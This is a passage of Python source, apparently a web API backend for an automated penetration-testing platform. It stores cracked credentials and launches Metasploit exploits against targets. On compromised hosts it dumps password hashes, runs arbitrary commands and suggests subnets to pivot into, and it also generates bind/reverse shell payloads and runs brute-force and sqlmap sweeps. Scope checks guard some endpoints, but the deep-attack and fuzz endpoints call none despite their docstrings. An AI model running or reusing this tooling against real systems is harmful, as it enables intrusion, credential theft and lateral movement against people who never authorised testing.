        family = next((f for f in eligible if f in service), None)
        if not family:
            continue
        attack_svc = {
            "ssh": "ssh",
            "ftp": "ftp",
            "telnet": "telnet",
            "mysql": "mysql",
            "http": "http-basic",
            "https": "http-basic",
            "http-alt": "http-basic",
        }.get(family, "http-basic")
        targets.append(
            {
                "ip": r[0],
                "port": r[1],
                "service": service,
                "version": r[3],
                "product": r[4],
                "attack_service": attack_svc,
                "creds_found": (r[0], r[1]) in cred_host_ports,
            }
        )
    return {"targets": targets, "count": len(targets)}


@router.get("/passattack/creds/all")
def pass_attack_creds() -> dict[str, Any]:
    """All credentials found by password attacks in this session."""
    conn = _neighbor_db()
    rows = conn.execute(
        "SELECT host, port, service, user, password, found_at FROM found_creds ORDER BY found_at DESC"
    ).fetchall()
    conn.close()
    return {
        "creds": [
            {
                "host": r[0],
                "port": r[1],
                "service": r[2],
                "user": r[3],
                "password": r[4],
                "found_at": r[5],
            }
            for r in rows
        ],
        "count": len(rows),
    }


def _do_web_probe(host: str, port: int) -> dict[str, Any]:
    """GET-level probe of an HTTP(S) surface: server header, title, admin paths."""
    import urllib.error
    import urllib.request

    scheme = "https" if port in (443, 8443) else "http"
    base = f"{scheme}://{host}:{port}"

    headers = {"User-Agent": "h4k-webprobe/1.0"}
    result: dict[str, Any] = {
        "host": host,
        "port": port,
        "base": base,
        "title": None,
        "server": None,
        "paths": [],
    }

    def _get(url: str) -> tuple[int, str, dict[str, str]]:
        try:
            with urllib.request.urlopen(  # nosec B310 - fixed scheme, lab targets
                urllib.request.Request(url, headers=headers), timeout=4
            ) as resp:
                return (
                    resp.status,
                    resp.read(2048).decode("utf-8", errors="replace"),
                    dict(resp.headers),
                )
        except urllib.error.HTTPError as exc:
            return exc.code, "", dict(exc.headers or {})
        except Exception:
            return 0, "", {}

    status, body, hdrs = _get(f"{base}/")
    if not status:
        raise HTTPException(status_code=502, detail=f"no HTTP response from {base}")
    result["server"] = hdrs.get("Server") or hdrs.get("server")
    import re as _re

    m = _re.search(r"<title[^>]*>(.*?)</title>", body, _re.IGNORECASE | _re.DOTALL)
    if m:
        result["title"] = m.group(1).strip()[:120]

    admin_paths = [
        "/admin",
        "/admin/",
        "/login",
        "/login/",
        "/api",
        "/config",
        "/setup",
        "/index.php",
        "/management",
    ]
    for p in admin_paths:
        pstatus, _, _ = _get(f"{base}{p}")
        if pstatus in (200, 301, 302, 401, 403):
            result["paths"].append({"path": p, "status": pstatus})

    return result


@router.post("/webprobe")
def web_probe(req: dict[str, Any]) -> dict[str, Any]:
    """Probe an HTTP(S) service: server header, page title, common admin paths.

    Read-only recon enrichment for the Default-Cred Targets card — no exploit,
    no brute force, just GETs. Scope-enforced.
    """
    host = (req.get("host") or "").strip()
    port = int(req.get("port") or 80)
    if not host:
        raise HTTPException(status_code=422, detail="host required")
    _demand_scope(host)
    return _do_web_probe(host, port)


@router.get("/passattack/{job_id}")
def pass_attack_status(job_id: str) -> dict[str, Any]:
    job = _passattack_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="password attack job not found")
    return job


@router.get("/exploit-candidates")
def exploit_candidates(service: str, port: int | None = None) -> dict[str, Any]:
    """Alternative MSF exploit modules for a failed-finding escalation ladder.

    Offline-first: modules attached to CVEs that mention this service, plus the
    static service->module map. (Iterating every MSF module over RPC is slow
    and unreliable — the curated path is faster and more relevant.)
    """
    blob = f"{service} {port or ''}".lower()
    mods: list[str] = []
    cve_db = _get_cve_db()
    if cve_db is not None:
        for cve in cve_db.cves:
            mod = cve.get("msf_module") or ""
            if not mod.startswith("exploit/"):
                continue
            svc_list = [s.lower() for s in cve.get("service", [])]
            prod = str(cve.get("product", "")).lower()
            if service.lower() in svc_list or prod in blob or prod == service.lower():
                mods.append(mod)
    try:
        from services.attack import STATIC_SERVICE_MODULES

        s = service.lower()
        mapped = STATIC_SERVICE_MODULES.get(s)
        if not mapped:
            for key, module in STATIC_SERVICE_MODULES.items():
                if key in s:
                    mapped = module
                    break
        if mapped:
            mods.append(mapped)
    except Exception:  # pragma: no cover - defensive
        pass
    mods = list(dict.fromkeys(mods))[:12]
    return {"service": service, "candidates": mods, "count": len(mods)}


@router.get("/neighbors/fingerprint/status/{job_id}")
def fingerprint_status(job_id: str) -> dict[str, Any]:
    job = _fingerprint_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="fingerprint job not found")
    return job


@router.get("/neighbors/fingerprint/results/{job_id}")
def fingerprint_results(job_id: str) -> dict[str, Any]:
    job = _fingerprint_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="fingerprint job not found")
    if job["status"] != "done":
        raise HTTPException(status_code=202, detail="scan not yet complete")
    return {"results": job.get("results", []), "count": len(job.get("results", []))}


@router.get("/graph")
def get_graph() -> dict[str, Any]:
    """Return the current MSF workspace as a host->port->service graph,
    merged with any neighbor hosts discovered via /api/neighbors/scan that
    have not yet been port-scanned.

    Graph shape:
      nodes:  [{id, label, type, os, vendor, service_count}]
      edges:  [{source, target, type, port, service, state}]
    """
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")

    workspace = msf.current_workspace()
    hosts = msf.hosts(workspace)
    services = msf.services(workspace)

    eng_id, eng_store = _active_scope()
    # `in_scope` takes (engagement_id, host) -- bind the engagement here so the
    # probe below can be called with just a host.
    out_of_scope_probe = (
        (lambda host: eng_store.in_scope(eng_id, host))
        if (eng_id and eng_store)
        else None
    )

    vuln_count_by_host: dict[str, int] = {}
    for v in _load_neighbor_vulns():
        vuln_count_by_host[v["ip"]] = vuln_count_by_host.get(v["ip"], 0) + 1

    session_hosts: set[str] = set()
    with suppress(Exception):
        for sess in (msf.sessions() or {}).values():
            host = sess.get("target_host") or sess.get("host") or ""
            if host:
                session_hosts.add(str(host))
    with suppress(Exception):
        conn = _neighbor_db()
        for row in conn.execute("SELECT host FROM exploit_sessions"):
            if row[0]:
                session_hosts.add(str(row[0]))
        conn.close()

    msf_node_ids: set[str] = set()
    nodes = []
    for h in hosts:
        addr = h.get("host") or h.get("address")
        if not addr:
            continue
        msf_node_ids.add(addr)
        nodes.append(
            {
                "id": addr,
                "label": addr,
                "type": "host",
                "os": h.get("os"),
                "vendor": h.get("name"),
                "service_count": 0,
                "vuln_count": vuln_count_by_host.get(addr, 0),
                "has_session": addr in session_hosts,
                "out_of_scope": bool(
                    addr and out_of_scope_probe and not out_of_scope_probe(addr)
                ),
            }
        )

    edges = []
    svc_count_by_host: dict[str, int] = {}
    for s in services:
        host = s.get("host") or s.get("address")
        port = s.get("port")
        if not host or port is None:
            continue
        svc_count_by_host[host] = svc_count_by_host.get(host, 0) + 1
        edges.append(
            {
                "source": host,
                "target": f"{host}:{port}",
                "type": "service",
                "port": port,
                "proto": s.get("proto", "tcp"),
                "service": s.get("name"),
                "state": s.get("state"),
                "info": s.get("info"),
            }
        )

    neighbor_svcs = _load_neighbor_services()
    for ip, info in _load_neighbor_hosts().items():
        if ip in msf_node_ids:
            continue
        vendor = info.get("vendor")
        hostname = info.get("hostname")
        os_val = info.get("os") or (_vendor_to_os(vendor) if vendor else None)
        nodes.append(
            {
                "id": ip,
                "label": ip,
                "type": "host",
                "os": os_val,
                "vendor": vendor or hostname or None,
                "service_count": len(neighbor_svcs.get(ip, [])),
                "vuln_count": vuln_count_by_host.get(ip, 0),
                "has_session": ip in session_hosts,
                "out_of_scope": bool(out_of_scope_probe and not out_of_scope_probe(ip)),
            }
        )
        msf_node_ids.add(ip)

    for ip, svcs in neighbor_svcs.items():
        for svc in svcs:
            edges.append(
                {
                    "source": ip,
                    "target": f"{ip}:{svc['port']}",
                    "type": "service",
                    "port": svc["port"],
                    "proto": svc.get("proto", "tcp"),
                    "service": svc.get("service"),
                    "state": svc.get("state", "unknown"),
                    "info": (svc.get("product") or "")
                    + (" " + svc["version"] if svc.get("version") else ""),
                }
            )
            svc_count_by_host[ip] = svc_count_by_host.get(ip, 0) + 1

    for node in nodes:
        node["service_count"] = svc_count_by_host.get(node["id"], 0)

    return {"nodes": nodes, "edges": edges}


@router.post("/attack")
def attack_target(req: AttackRequest, background: BackgroundTasks) -> dict[str, Any]:
    """OPT-IN only: launch active attacks against an authorized target."""
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")
    _demand_scope(req.host or req.target)
    job_id = uuid.uuid4().hex[:12]
    job = {
        "id": job_id,
        "target": req.target,
        "status": "queued",
        "attacks": [],
        "created": datetime.now(UTC).isoformat(),
    }
    _attack_jobs[job_id] = job
    background.add_task(_run_attack, job, req, msf)
    return {"job_id": job_id, "status": "queued"}


def _run_attack(job: dict[str, Any], req: AttackRequest, msf: MsfClient) -> None:
    from services.attack import AttackService

    svc = AttackService(msf, progress=lambda m, p: _update(job, message=m))
    known = _attack_cache.get(req.target) or []
    # credential-driven modules unlock with verified creds from password attacks
    for cred in _load_found_creds(host=req.host or req.target, port=req.port):
        known.append(
            {
                "host": cred["host"],
                "service": cred["service"],
                "user": cred["user"],
                "password": cred["password"],
                "verified": True,
            }
        )
    if any(c.get("verified") for c in known):
        _update(
            job,
            message="running exploit modules (verified credentials available)",
        )
    _update(job, status="running")
    try:
        attacks = svc.run(req, known)
        opened = _record_sessions(attacks)
        for a in opened:
            recon = _post_exploit_recon(a["session_id"])
            a["recon"] = recon
        if opened:
            n = len(opened)
            _update(
                job,
                status="done",
                message=f"attack complete — {n} session(s) opened, quick recon captured",
            )
            _update(job, attacks=attacks)
        else:
            _update(job, attacks=attacks, status="done", message="attack complete")
    except Exception as exc:  # pragma: no cover - defensive
        logger.exception("attack job failed")
        _update(job, status="error", error=str(exc), message="attack failed")


def _load_found_creds(host: str | None, port: int | None) -> list[dict[str, Any]]:
    """Verified credentials from the password-attack card, host/service aware."""
    conn = _neighbor_db()
    if host and port:
        rows = conn.execute(
            "SELECT host, port, service, user, password FROM found_creds WHERE host = ? AND port = ?",
            (host, port),
        ).fetchall()
    elif host:
        rows = conn.execute(
            "SELECT host, port, service, user, password FROM found_creds WHERE host = ?",
            (host,),
        ).fetchall()
    else:
        rows = conn.execute(
            "SELECT host, port, service, user, password FROM found_creds"
        ).fetchall()
    conn.close()
    return [
        {"host": r[0], "port": r[1], "service": r[2], "user": r[3], "password": r[4]}
        for r in rows
    ]


def _record_sessions(attacks: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Persist sessions opened by successful exploits into the neighbors DB,
    then run the standard post-exploit recon set on each and store the output."""
    from datetime import UTC, datetime

    opened: list[dict[str, Any]] = []
    conn = _neighbor_db()
    now = datetime.now(UTC).isoformat()
    for a in attacks:
        sid = a.get("session_id")
        if a.get("result") == "success" and sid:
            logger.warning(
                "[attack] SESSION OPENED on %s via %s (msf session %s)",
                a.get("host"),
                a.get("module"),
                sid,
            )
            conn.execute(
                "INSERT OR REPLACE INTO exploit_sessions (msf_session_id, host, port, module, opened_at) "
                "VALUES (?, ?, ?, ?, ?)",
                (str(sid), a.get("host", ""), a.get("port"), a.get("module"), now),
            )
            opened.append(a)
    conn.commit()
    conn.close()
    return opened


def _post_exploit_recon(msf_session_id: str) -> dict[str, str]:
    """Run the standard proof-of-access set on a fresh session.

    sysinfo/getuid prove code execution; hashdump is where the next move
    lives. Output is stored so the report can show what the session yielded.
    """
    results: dict[str, str] = {}
    conn = _neighbor_db()
    conn.execute(
        "CREATE TABLE IF NOT EXISTS session_recon ("
        "  msf_session_id TEXT NOT NULL,"
        "  command        TEXT NOT NULL,"
        "  output         TEXT NOT NULL,"
        "  at             TEXT NOT NULL,"
        "  PRIMARY KEY (msf_session_id, command)"
        ")"
    )
    conn.commit()
    msf = _get_msf()
    if msf is None:
        conn.close()
        return results
    sess = None
    try:
        sess = msf.client.sessions.session(str(msf_session_id))
    except Exception:
        sess = None
    if sess is None:
        conn.close()
        return results
    for cmd in ("sysinfo", "getuid", "ifconfig", "hashdump"):
        with suppress(Exception):
            out = str(sess.run_shell_cmd(cmd))[:600]
        if out:
            results[cmd] = out
            conn.execute(
                "INSERT OR REPLACE INTO session_recon (msf_session_id, command, output, at) "
                "VALUES (?, ?, ?, ?)",
                (str(msf_session_id), cmd, out, datetime.now(UTC).isoformat()),
            )
    # pivot suggestion: subnets reachable through this session that the
    # session store has not seen yet — surfaced to the operator, never scanned
    import re

    ifcfg = results.get("ifconfig") or ""
    subnets: list[str] = []
    known_hosts: set[str] = set()
    try:
        c2 = _neighbor_db()
        known_hosts = {
            r[0] for r in c2.execute("SELECT ip FROM discovered_hosts").fetchall()
        }
        c2.close()
    except Exception:
        pass
    for ip_match in re.findall(
        r"(?:inet addr:?|inet )((?:\d{1,3}\.){3}\d{1,3})", ifcfg
    ):
        ip = ip_match.strip()
        parts = ip.split(".")
        if ip in known_hosts or ip.startswith(("127.", "10.7.")):
            continue
        if len(parts) == 4 and all(p.isdigit() for p in parts):
            subnets.append(".".join(parts[:3]) + ".0/24")
    subnets = list(dict.fromkeys(subnets))[:3]
    if subnets:
        results["pivot_subnets"] = ",".join(subnets)
        logger.info(
            "[pivot] session %s exposes new subnet(s): %s",
            msf_session_id,
            ", ".join(subnets),
        )
    conn.commit()
    conn.close()
    return results


@router.get("/attack/{job_id}")
def attack_status(job_id: str) -> dict[str, Any]:
    job = _attack_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="attack job not found")
    return job


# ---- session console --------------------------------------------------------


@router.get("/sessions")
def list_sessions() -> dict[str, Any]:
    """Live MSF sessions + sessions recorded from this session's own exploits."""
    msf = _get_msf()
    live: list[dict[str, Any]] = []
    if msf is not None:
        with suppress(Exception):
            for sid, info in (msf.sessions() or {}).items():
                live.append(
                    {
                        "msf_session_id": str(sid),
                        "host": info.get("target_host") or info.get("host") or "",
                        "type": info.get("type") or info.get("info") or "",
                        "source": "msf",
                    }
                )
    recorded: list[dict[str, Any]] = []
    conn = _neighbor_db()
    try:
        rows = conn.execute(
            "SELECT msf_session_id, host, port, module, opened_at FROM exploit_sessions"
        ).fetchall()
        recorded = [
            {
                "msf_session_id": r[0],
                "host": r[1],
                "port": r[2],
                "module": r[3],
                "source": "recorded",
            }
            for r in rows
        ]
    finally:
        conn.close()
    known = {s["msf_session_id"] for s in live}
    for s in live:
        s["alive"] = True
    # Recorded sessions outlive msfrpcd restarts and dead handlers: keep them
    # as history, but never present a dead one as usable. The operator re-enters
    # via propagation or a fresh exploit (see the Persist phase).
    merged = live + [
        {**r, "alive": False} for r in recorded if r["msf_session_id"] not in known
    ]
    return {"sessions": merged, "count": len(merged)}


@router.post("/sessions/{msf_session_id}/cmd")
def session_cmd(msf_session_id: str, req: dict[str, Any]) -> dict[str, Any]:
    """Run a command on an open session (post-exploit console)."""
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")
    cmd = (req.get("command") or "").strip()
    if not cmd:
        raise HTTPException(status_code=422, detail="command required")

    try:
        sess = msf.client.sessions.session(msf_session_id)
    except Exception as exc:
        raise HTTPException(status_code=404, detail=f"no such session: {exc}") from exc
    if sess is None:
        raise HTTPException(status_code=404, detail="session closed or unknown")

    try:
        if hasattr(sess, "run_shell_cmd"):
            out = sess.run_shell_cmd(cmd)
            return {
                "session": msf_session_id,
                "command": cmd,
                "output": (out or "")[:4000],
            }
        # plain shell session: interactive read/write
        sess.write(cmd.encode() if isinstance(cmd, str) else cmd)
        import time as _time

        buf: str = ""
        deadline = _time.time() + 6
        while _time.time() < deadline:
            chunk = sess.read()
            if chunk:
                buf += chunk
                if _time.time() > deadline - 1:
                    break
            else:
                _time.sleep(0.4)
        return {"session": msf_session_id, "command": cmd, "output": buf[:4000]}
    except Exception as exc:
        raise HTTPException(
            status_code=500, detail=f"session command failed: {exc}"
        ) from exc


_toolkit_jobs: dict[str, dict[str, Any]] = {}


@router.post("/payload")
def generate_payload(req: dict[str, Any]) -> dict[str, Any]:
    """OPT-IN helper: render an msfvenom payload offline (no target touched).

    Used to stage bind/reverse shells for manual triggers
    (e.g. {"payload": "php/bind_php", "options": {"LPORT": 4445}}).
    Generation is local; *using* the payload is the aggressive step.
    """
    import re as _re

    from services.toolkit import ToolkitRunner

    payload = str(req.get("payload") or "").strip()
    if not _re.fullmatch(r"[A-Za-z0-9_/\-]+", payload):
        raise HTTPException(
            status_code=422, detail="payload required (e.g. php/bind_php)"
        )
    fmt = str(req.get("format") or "raw")
    if not _re.fullmatch(r"[A-Za-z0-9]+", fmt):
        raise HTTPException(status_code=422, detail="bad format")
    options = req.get("options") or {}
    if not isinstance(options, dict):
        raise HTTPException(status_code=422, detail="options must be an object")
    argv = ["msfvenom", "-p", payload]
    for key, val in options.items():
        if not _re.fullmatch(r"[A-Za-z0-9_]+", str(key)) or not _re.fullmatch(
            r"[\w.\-]+", str(val)
        ):
            raise HTTPException(status_code=422, detail=f"bad option {key!r}")
        argv += [f"{key}={val}"]
    argv += ["-f", fmt]
    runner = ToolkitRunner()
    result = runner.run_tool("msfvenom", argv, timeout=120)
    out = result["stdout"] + result["stderr"]
    return {
        "payload": payload,
        "format": fmt,
        "options": {k: str(v) for k, v in options.items()},
        "stdout": out[:20000],
        "rc": result["rc"],
        "timed_out": result["timed_out"],
        "status": result["status"],
    }


@router.post("/deepattack")
def deep_attack(req: DeepAttackRequest, background: BackgroundTasks) -> dict[str, Any]:
    """OPT-IN only: deeper non-Metasploit toolkit sweep (brute force, web vuln,
    smb enum, sqlmap, dns) via a separate toggle. Authorized scope only."""
    host = req.host or req.target
    job_id = uuid.uuid4().hex[:12]
    job = {
        "id": job_id,
        "target": req.target,
        "host": host,
        "services": req.services,
        "status": "queued",
        "results": [],
        "created": datetime.now(UTC).isoformat(),
    }
    _toolkit_jobs[job_id] = job
    background.add_task(_run_deep_attack, job, req, host)
    return {"job_id": job_id, "status": "queued"}


def _run_deep_attack(job: dict[str, Any], req: DeepAttackRequest, host: str) -> None:
    from services.toolkit import ToolkitPlan, ToolkitRunner

    runner = ToolkitRunner(progress=lambda m, p: _update(job, message=m))
    plan = ToolkitPlan.for_target(req)
    results: list[dict] = []
    # Flip to running up front: a hydra sweep runs for minutes and without this
    # the job reads "queued" for the whole of it.
    _update(job, status="running", message=f"running {len(plan)} toolkit step(s)")
    try:
        for step in plan:
            tool = step["tool"]
            # tag each result with the service it targets
            service = _service_for_tool(tool)
            out = runner.run_tool(tool, step["argv"])
            results.append(
                {
                    **out,
                    "host": host,
                    "service": service,
                }
            )
            # publish partial results so the monitor shows progress per tool
            _update(job, results=results)
        _update(job, status="done", message=f"{len(results)} toolkit step(s) complete")
    except Exception as exc:  # pragma: no cover - defensive
        # Without this a crashed sweep stays "running" forever in the monitor.
        logger.exception("deep toolkit sweep failed")
        _update(job, status="error", error=str(exc), results=results)


@router.get("/deepattack/{job_id}")
def deep_attack_status(job_id: str) -> dict[str, Any]:
    job = _toolkit_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="deep-attack job not found")
    return job


_fuzz_jobs: dict[str, dict[str, Any]] = {}


@router.get("/fuzz-workbench", response_model=FuzzWorkbenchCatalogResult)
def fuzz_workbench_catalog() -> FuzzWorkbenchCatalogResult:
    """List workbench presets, encoders, JWT algorithms and regex flags (#99).

    Fully offline and read-only: nothing is requested, resolved or executed.
    """
    from services.fuzz_workbench import catalog

    return FuzzWorkbenchCatalogResult(**catalog())


@router.post("/fuzz-workbench/dictionary", response_model=FuzzWorkbenchDictionaryResult)
def fuzz_workbench_dictionary(
    req: FuzzWorkbenchDictionaryRequest,
) -> FuzzWorkbenchDictionaryResult:
    """Merge entries/text/presets into one bounded, deduped dictionary (#99)."""
    from services.fuzz_workbench import build_dictionary

    try:
        result = build_dictionary(
            entries=req.entries,
            text=req.text,
            presets=req.presets,
            max_entries=req.max_entries,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return FuzzWorkbenchDictionaryResult(**result)


@router.post("/fuzz-workbench/encode", response_model=FuzzWorkbenchEncodeResult)
def fuzz_workbench_encode(req: FuzzWorkbenchEncodeRequest) -> FuzzWorkbenchEncodeResult:
    """Encode a payload independently under each encoding, or as one chain (#99)."""
    from services.fuzz_workbench import encode

    try:
        result = encode(req.payload, encodings=req.encodings, chain=req.chain)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return FuzzWorkbenchEncodeResult(**result)


@router.post("/fuzz-workbench/jwt", response_model=FuzzWorkbenchJwtResult)
def fuzz_workbench_jwt(req: FuzzWorkbenchJwtRequest) -> FuzzWorkbenchJwtResult:
    """Build an unsigned or HMAC-signed JWT from supplied JSON (#99).

    The signing key is used once for the HMAC and never returned.
    """
    from services.fuzz_workbench import build_jwt

    try:
        result = build_jwt(
            header=req.header,
            payload=req.payload,
            key=req.key,
            algorithm=req.algorithm,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return FuzzWorkbenchJwtResult(**result)


@router.post("/fuzz-workbench/regex", response_model=FuzzWorkbenchRegexResult)
def fuzz_workbench_regex(req: FuzzWorkbenchRegexRequest) -> FuzzWorkbenchRegexResult:
    """Test a regex over sample text and/or dictionary entries (#99).

    Returns match offsets for UI highlighting and a per-entry match count.
    """
    from services.fuzz_workbench import regex_check

    try:
        result = regex_check(
            pattern=req.pattern,
            text=req.text,
            entries=req.entries,
            flags=req.flags,
            max_matches=req.max_matches,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return FuzzWorkbenchRegexResult(**result)


@router.post("/fuzz-workbench/digest")
def fuzz_workbench_digest(req: FuzzWorkbenchDigestRequest) -> dict[str, Any]:
    """Offline Markdown digest of saved fuzz workbench results.

    Accepts saved dictionary/encode/jwt/regex responses, raw JSON text, content
    envelopes or ``None`` per section and returns a bounded, pastable Markdown
    handoff. Dictionary stats, encoded values, JWT metadata (never token or key
    material) and regex match/entry summaries are whitelisted; nothing is
    requested, stored, read from disk or the clock, or executed.
    """
    from services.fuzz_workbench import DIGEST_FILENAME, build_digest, render_digest

    try:
        report = build_digest(
            req.dictionary,
            req.encode,
            req.jwt,
            req.regex,
            label=req.label,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return {
        "fmt": "md",
        "markdown": render_digest(report),
        "filename": DIGEST_FILENAME,
        "label": report["label"],
        "summary": report["summary"],
        "dictionary": report["dictionary"],
        "encode": report["encode"],
        "jwt": report["jwt"],
        "regex": report["regex"],
        "skipped_rows": report["skipped_rows"],
        "errors": report["errors"],
        "errors_truncated": report["errors_truncated"],
        "read_only": True,
    }


@router.post("/coverage/import", response_model=CoverageImportResult)
def coverage_import(req: CoverageImportRequest) -> CoverageImportResult:
    """Turn an llvm-cov HTML report or lcov tracefile into a coverage badge (#62).

    Exactly one of `lcov` and `html` is accepted. Totals, a sorted per-file
    table, a shields.io-shaped badge and an optional threshold gate are
    deterministic and fully offline — nothing is run, read or fetched.
    """
    from services.coverage_import import analyze

    try:
        result = analyze(
            lcov=req.lcov,
            html=req.html,
            threshold=req.threshold,
            label=req.label,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return CoverageImportResult(**result)


@router.post("/openapi/import", response_model=OpenApiImportResult)
def openapi_import(req: OpenApiImportRequest) -> OpenApiImportResult:
    """Plan fuzz targets from an operator-supplied OpenAPI/Swagger spec (#55).

    The document is parsed offline into sorted method/URL/parameter/body
    mutation points. Nothing is fetched or called; the operator chooses a
    target and runs the fuzzer explicitly.
    """
    from services.openapi_import import analyze

    try:
        result = analyze(
            spec=req.spec,
            base_url=req.base_url,
            include_methods=req.include_methods,
            max_targets=req.max_targets,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return OpenApiImportResult(**result)


@router.post("/har/import", response_model=HarImportResult)
def har_import(req: HarImportRequest) -> HarImportResult:
    """Turn an operator-supplied HAR export into redacted fuzz seeds.

    The HAR JSON is parsed offline into sorted, deduped HTTP request seeds
    (method, URL, selected safe headers, redacted body template). Cookie and
    authorization values, URL userinfo, sensitive query/body fields and common
    token shapes are scrubbed. Nothing is fetched, replayed or called; the
    operator chooses a seed and runs the fuzzer explicitly.
    """
    from services.har_import import analyze

    try:
        result = analyze(har=req.har, max_seeds=req.max_seeds)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return HarImportResult(**result)


@router.post("/graphql/import", response_model=GraphQLImportResult)
def graphql_import(req: GraphQLImportRequest) -> GraphQLImportResult:
    """Plan probe targets from an operator-supplied introspection result (#54).

    The introspection JSON is parsed offline into sorted operation documents
    with nested selections, typed variables and mutation points. No
    introspection query is sent and nothing is fetched or called; the operator
    chooses a target and runs it explicitly.
    """
    from services.graphql_import import analyze

    try:
        result = analyze(
            schema_text=req.schema_text,
            base_url=req.base_url,
            depth=req.depth,
            include_types=req.include_types,
            max_targets=req.max_targets,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return GraphQLImportResult(**result)


@router.post("/grpc/import", response_model=GrpcImportResult)
def grpc_import(req: GrpcImportRequest) -> GrpcImportResult:
    """Plan gRPC method targets from an operator-supplied reflection dump (#53).

    The `FileDescriptorSet` JSON (the reflection reply decoded to protobuf
    JSON) is parsed offline into sorted method paths with streaming flags,
    type-shaped request templates and field mutation points. No reflection
    request is sent, no channel is opened and nothing is fetched or called; the
    operator chooses a method and sends it explicitly.
    """
    from services.grpc_import import analyze

    try:
        result = analyze(
            descriptor_text=req.descriptor_text,
            target=req.target,
            depth=req.depth,
            include_services=req.include_services,
            max_targets=req.max_targets,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return GrpcImportResult(**result)


@router.post("/fuzz/bisect", response_model=BisectResult)
def fuzz_bisect(req: BisectRequest) -> BisectResult:
    """Halve a crashing input to its minimal trigger (Backlog #59).

    Offline `marker` mode never touches the network; with `url`, shrunken
    candidates are replayed at that endpoint only (opt-in). Sandbox returns a
    canned bisection without touching anything.
    """
    from services import sandbox as sandbox_mode
    from services.bisect import MAX_INPUT_BYTES, bisect_input, sandbox_result

    if req.input_b64 is not None:
        try:
            data = base64.b64decode(req.input_b64, validate=True)
        except (TypeError, ValueError) as exc:
            raise HTTPException(
                status_code=400, detail=f"bad base64 input: {exc}"
            ) from exc
    elif req.input is not None:
        data = req.input.encode("utf-8")
    else:
        raise HTTPException(status_code=400, detail="input or input_b64 required")
    if not data:
        raise HTTPException(status_code=400, detail="input required (nothing to halve)")
    if len(data) > MAX_INPUT_BYTES:
        raise HTTPException(
            status_code=400, detail=f"input too large (max {MAX_INPUT_BYTES} bytes)"
        )
    if not req.url and not req.marker:
        raise HTTPException(
            status_code=400, detail="marker required when no url is supplied"
        )
    if not req.url and req.marker.encode("utf-8") not in data:
        raise HTTPException(
            status_code=400,
            detail="original input is not interesting — check the marker",
        )
    if req.url:
        parsed = urllib.parse.urlparse(req.url)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            raise HTTPException(status_code=400, detail="url must be an http(s) URL")
    if sandbox_mode.enabled():
        return BisectResult(**sandbox_result())
    try:
        result = bisect_input(
            data,
            marker=req.marker,
            url=req.url,
            method=req.method,
            status_ge=req.status_ge,
            max_rounds=req.max_rounds,
            timeout=req.timeout,
        )
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    return BisectResult(**result)


@router.post("/fuzz")
def run_fuzz(req: FuzzRequest, background: BackgroundTasks) -> dict[str, Any]:
    """LAB-ONLY: fuzz a service you own to surface NEW bug candidates.

    Mutates input vectors toward the target and flags connection teardown,
    server errors, hangs, or service-loss as potential bug candidates for
    responsible disclosure. Must target a host you control.
    """
    if not (req.host or req.target):
        raise HTTPException(status_code=400, detail="no target")
    host = req.host or req.target
    port = req.port or (443 if req.scheme == "https" else 80)
    job_id = uuid.uuid4().hex[:12]
    job = {
        "id": job_id,
        "target": req.target,
        "host": host,
        "service": req.service,
        "port": port,
        "iterations": req.iterations,
        "status": "running",
        "candidates": [],
        "created": datetime.now(UTC).isoformat(),
    }
    _fuzz_jobs[job_id] = job
    background.add_task(_run_fuzz, job, req, host, port)
    return {"job_id": job_id, "status": "running"}


def _run_fuzz(job: dict[str, Any], req: FuzzRequest, host: str, port: int) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", message="fuzzing")
    from services.fuzzer import LabFuzzer

    fuzzer = LabFuzzer(
        progress=lambda msg, pct: _update(job, message=msg, progress=pct),
        timeout=req.timeout,
        iterations=req.iterations,
    )
    try:
        candidates = fuzzer._fuzz_http(host, port, req.scheme)
        # `count` is the number of DISTINCT crashes, not inputs executed.
        # Dedup happens in CrashRegistry; counting raw execs here is what
        # makes a fuzzer look like it found 40000 bugs when it found 1.
        job["candidates"] = candidates
        job["count"] = len(candidates)
        job["stats"] = fuzzer.stats
        _update(job, status="done", progress=100.0, message="fuzz complete")
    except Exception as exc:  # pragma: no cover - defensive
        logger.exception("fuzz job failed")
        _update(job, status="error", error=str(exc), message="fuzz failed")


@router.get("/fuzz/{job_id}")
def fuzz_status(job_id: str) -> dict[str, Any]:
    job = _fuzz_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="fuzz job not found")
    return job


@router.post("/fuzz/{job_id}/abort")
def fuzz_abort(job_id: str) -> dict[str, Any]:
    job = _fuzz_jobs.get(job_id)
    if not job:
        raise HTTPException(status_code=404, detail="fuzz job not found")
    job["status"] = "abort_requested"
    logger.info("[fuzz %s] abort requested", job_id)
    return {"status": "abort_requested"}


_cfuzz_jobs: dict[str, dict[str, Any]] = {}


@router.post("/container_surfaces")
def container_surfaces(req: dict[str, Any]) -> dict[str, Any]:
    """Read-only inventory of fuzzable container runtimes (no packets mutated)."""
